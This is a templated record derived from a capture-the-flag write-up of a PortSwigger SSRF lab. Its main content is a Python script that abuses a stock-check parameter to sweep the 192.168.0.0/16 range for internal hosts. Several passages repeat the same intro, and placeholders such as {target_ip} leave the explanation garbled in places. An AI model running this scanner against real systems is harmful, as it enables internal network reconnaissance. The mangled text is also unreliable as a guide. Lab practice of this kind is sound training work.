# Basic SSRF against another back-end system

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A5B7420A14DE0DC`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Server-Side-Request-Forgery/SSRF-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Request-Forgery/SSRF-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Basic SSRF against another back-end system! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Basic SSRF against another back-end system! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Basic SSRF against another back-end system and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

python

## Phases

### exploitation: Exploitation

Home page: In the previous lab, we found that there is a Server-Side Request Forgery(SSRF) vulnerability in the stock check functionality: When we clicked the Check stock button, it'll send a POST request to /product/stock, with parameter stockApi, and the value is interesting: URL decoded: As you can see, it's fetching data from an internal system. Note: IPv4 class C private IP address range is from {target_ip} to {target_ip}. Now, what if I change the IP address to {target_ip}? HTTP status

Documented artifact:
http://{target_ip}:8080/product/stock/check?productId=1&storeId=1

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Request-Forgery]
└─# python3 ssrf_priv_ip.py
[+] Found valid internal IP addres: {target_ip}

### exploitation: Exploitation (command 2)

Home page: In the previous lab, we found that there is a Server-Side Request Forgery(SSRF) vulnerability in the stock check functionality: When we clicked the Check stock button, it'll send a POST request to /product/stock, with parameter stockApi, and the value is interesting: URL decoded: As you can see, it's fetching data from an internal system. Note: IPv4 class C private IP address range is from {target_ip} to {target_ip}. Now, what if I change the IP address to {target_ip}? HTTP status

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def sendRequest(url, cookie, IP):
    # Exclude IP {target_ip}, which is the stock API address
    if IP == '{target_ip}':
        return

    data = {
        'stockApi': f'http://{IP}:8080/'
    }

    # Send a POST request to /product/stock, and the data is SSRF payload
    postStockStatusCode = requests.post(url, cookies=cookie, data=data).status_code

    # Using \r to clean previous line
    print(f'[*] Trying IP: {IP}', end='\r')

    if postStockStatusCode != 500:
        print(f'[+] Found valid internal IP addres: {IP}')

def main():
    url = 'https://0ac0003804fb904cc09c4fbf00ec00dc.web-security-academy.net/product/stock'
    cookie = {'session': 'SJCJgVBSnjDBYBwoVILv3a5gcV5F2PQ4'}

    # Generate a list of class C IPv4 private IP addresses, from {target_ip} to {target_ip}
    listIPAddress = list()

    for thridOctet in range(256):
        for fourthOctet in range(256):
            listIPAddress.append(f'192.168.{thridOctet}.{fourthOctet}')

    # For each private IP address, spawn a new thread to function sendRequest(url, cookie, IP)
    for IP in listIPAddress:
        thread = Thread(target=sendRequest, args=(url, cookie, IP))
        thread.start()

        # You can adjust how fast of each connection, 0.1s is recommended 
        sleep(0.1)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Request-Forgery]
└─# python3 ssrf_priv_ip.py
[+] Found valid internal IP addres: {target_ip}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Server-Side-Request-Forgery/SSRF-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Request-Forgery/SSRF-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
